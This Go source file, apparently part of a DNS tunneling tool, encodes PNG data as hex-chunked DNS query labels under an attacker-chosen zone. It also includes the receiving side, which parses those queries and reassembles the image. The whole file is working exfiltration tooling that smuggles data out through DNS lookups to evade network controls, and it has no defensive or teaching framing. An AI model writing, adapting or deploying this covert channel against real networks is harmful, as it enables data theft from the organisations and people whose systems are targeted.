package exfil

import (
	"bytes"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"strconv"
	"strings"
)

// Query labels (relative to zone root): q.<session>.<seq>.<hexchunk>.exfil
// Max hex per label is 62 (31 bytes raw). seq is 6 digits.

const (
	MaxRawPerChunk = 31
	HeaderBytes    = 4 // uint32 BE total PNG length at start of chunk 0
)

// BuildQueryName returns the FQDN for one exfiltration query (without trailing dot).
func BuildQueryName(zone string, session string, seq int, chunk []byte) string {
	zone = strings.TrimSuffix(strings.TrimSpace(zone), ".")
	h := hex.EncodeToString(chunk)
	if len(h) > 62 {
		return ""
	}
	seqStr := fmt.Sprintf("%06d", seq)
	return fmt.Sprintf("q.%s.%s.%s.%s", session, seqStr, h, zone)
}

// ParseQueryName extracts session, sequence, and raw bytes from a query name.
// name is the full FQDN (e.g. from dns.Msg.Question[0].Name).
func ParseQueryName(zone string, name string) (session string, seq int, payload []byte, ok bool) {
	zone = strings.ToLower(strings.TrimSuffix(strings.TrimSpace(zone), "."))
	name = strings.ToLower(strings.TrimSuffix(strings.TrimSpace(name), "."))
	suffix := "." + zone
	if !strings.HasSuffix(name, suffix) {
		return "", 0, nil, false
	}
	rel := strings.TrimSuffix(name, suffix)
	parts := strings.Split(rel, ".")
	if len(parts) != 4 || parts[0] != "q" {
		return "", 0, nil, false
	}
	session = parts[1]
	seq64, err := strconv.ParseInt(parts[2], 10, 32)
	if err != nil {
		return "", 0, nil, false
	}
	seq = int(seq64)
	if len(parts[3])%2 != 0 {
		return "", 0, nil, false
	}
	payload, err = hex.DecodeString(parts[3])
	if err != nil {
		return "", 0, nil, false
	}
	return session, seq, payload, true
}

// SplitPayload splits PNG bytes into chunks for exfiltration.
// First chunk is HEADER_BYTES length prefix + as much PNG as fits in MaxRawPerChunk.
func SplitPayload(png []byte) [][]byte {
	total := uint32(len(png))
	firstBody := MaxRawPerChunk - HeaderBytes
	if firstBody < 0 {
		firstBody = 0
	}
	var out [][]byte
	first := make([]byte, HeaderBytes+min(firstBody, len(png)))
	binary.BigEndian.PutUint32(first, total)
	copy(first[HeaderBytes:], png)
	out = append(out, first)
	rest := png[min(firstBody, len(png)):]
	for len(rest) > 0 {
		n := min(MaxRawPerChunk, len(rest))
		chunk := make([]byte, n)
		copy(chunk, rest[:n])
		out = append(out, chunk)
		rest = rest[n:]
	}
	return out
}

func min(a, b int) int {
	if a < b {
		return a
	}
	return b
}

// ExpectedNumChunks returns how many DNS queries carry the full PNG for a given total size.
func ExpectedNumChunks(totalPNG uint32) int {
	if totalPNG == 0 {
		return 1
	}
	t := int(totalPNG)
	first := min(27, t)
	rem := t - first
	if rem <= 0 {
		return 1
	}
	return 1 + (rem+MaxRawPerChunk-1)/MaxRawPerChunk
}

// SessionComplete reports whether all chunks for this PNG are present.
func SessionComplete(chunks map[int][]byte) bool {
	if len(chunks) == 0 {
		return false
	}
	c0, ok := chunks[0]
	if !ok || len(c0) < HeaderBytes {
		return false
	}
	total := binary.BigEndian.Uint32(c0[:HeaderBytes])
	need := ExpectedNumChunks(total)
	if len(chunks) < need {
		return false
	}
	for i := 0; i < need; i++ {
		if _, ok := chunks[i]; !ok {
			return false
		}
	}
	return true
}

// AssembleFromChunks merges ordered chunks into the original PNG using chunk 0 header.
func AssembleFromChunks(chunks map[int][]byte) ([]byte, error) {
	if len(chunks) == 0 {
		return nil, fmt.Errorf("no chunks")
	}
	c0, ok := chunks[0]
	if !ok {
		return nil, fmt.Errorf("missing chunk 0")
	}
	if len(c0) < HeaderBytes {
		return nil, fmt.Errorf("chunk 0 too short")
	}
	expected := binary.BigEndian.Uint32(c0[:HeaderBytes])
	var buf bytes.Buffer
	buf.Grow(int(expected))
	buf.Write(c0[HeaderBytes:])
	maxSeq := 0
	for s := range chunks {
		if s > maxSeq {
			maxSeq = s
		}
	}
	for seq := 1; seq <= maxSeq; seq++ {
		part, ok := chunks[seq]
		if !ok {
			return nil, fmt.Errorf("missing chunk %d", seq)
		}
		buf.Write(part)
	}
	raw := buf.Bytes()
	if uint32(len(raw)) != expected {
		return nil, fmt.Errorf("length mismatch: want %d got %d", expected, len(raw))
	}
	return raw, nil
}
